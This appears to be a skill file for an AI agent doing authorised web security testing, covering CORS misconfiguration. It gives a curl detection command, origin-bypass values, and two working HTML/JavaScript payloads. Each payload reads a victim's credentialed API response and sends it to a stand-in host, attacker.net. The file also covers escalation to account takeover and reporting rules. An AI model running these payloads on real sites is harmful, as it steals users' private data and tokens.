---
name: cors-misconfiguration
description: "CORS misconfiguration testing. Use when an authenticated API returns Access-Control-Allow-Credentials:true and you can influence the allowed origin."
metadata:
  user-invocable: "true"
---

# CORS Misconfiguration

## Shortcut
Send `Origin: https://evil.com` to a credentialed API endpoint and read the response headers. The exploitable combo is `Access-Control-Allow-Credentials: true` + an `Access-Control-Allow-Origin` you control (reflected origin, `null`, or a loose-regex bypass). Then host JS on your origin that does `withCredentials` fetch and exfiltrates the victim's response.

## Detection
```bash
curl -s -o /dev/null -D - https://target/api/me -H "Origin: https://evil.com" -b "$COOKIE" | grep -i access-control
```
- Use GET, not HEAD (`-I`), and send your login: some apps set the headers only then. Try a second made-up origin too: a name that is on a list is no reflection.
- `ACAO: https://evil.com` + `ACAC: true` -> reflected origin, exploitable.
- `ACAO: null` + `ACAC: true` -> exploit from a sandboxed iframe.
- Does the cookie travel? A session cookie with `SameSite=Lax` (the default in Chrome) or `Strict` isn't sent by a `fetch` from another site: then only a same-site origin (a subdomain with XSS or a takeover) works. It needs `SameSite=None; Secure`. Firefox and Safari keep third-party cookies apart even then: say in which browser it worked. A token in an `Authorization` header is never sent by itself.

## Payloads
Reflected-origin exfil (host on evil.com):
```html
<script>
var r=new XMLHttpRequest();
r.onload=()=>fetch('https://attacker.net/log?d='+btoa(r.responseText));
r.open('GET','https://victim.com/api/me',true);r.withCredentials=true;r.send();
</script>
```
`null` origin (sandboxed data: iframe sends `Origin: null`):
```html
<iframe sandbox="allow-scripts" src="data:text/html,<script>
var r=new XMLHttpRequest();r.onload=()=>location='https://attacker.net/?'+encodeURIComponent(r.responseText);
r.open('GET','https://victim.com/api/me',true);r.withCredentials=true;r.send();</script>"></iframe>
```

## Bypasses
Bad origin validation:
```
Origin: https://evilexample.com        # prefix/suffix match passes
Origin: https://apiiexample.com        # unescaped dot in regex ^api.example.com$
Origin: https://example.com.evil.com   # suffix check
Origin: https://sub.example.com        # if any *.example.com trusted + you have XSS there
```
Trusted subdomain with XSS -> run the CORS exploit from there.

## Escalation & Impact
- Read the victim's API response = PII/token/CSRF-token theft. Chain a stolen CSRF token into state-changing requests -> ATO.

## Proof
- Your page on another site shows one value of your test account (mail address, id) in a real browser.

## Do not report
- The headers in curl alone. `*` without credentials on public data. A reflected origin where no cookie travels.

## Tools
- [Corsy](https://github.com/s0md3v/Corsy), [CORScanner](https://github.com/chenjj/CORScanner), Burp (manually tamper `Origin`).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CORS%20Misconfiguration
- https://portswigger.net/web-security/cors

## Also: WordPress, scripts with data
- WordPress answers every Origin with credentials allowed, by design: without X-WP-Nonce the request counts as a guest. No finding, unless private data is really read in a browser.
- Data in a .js file or a callback answer leaks without CORS: xssi.
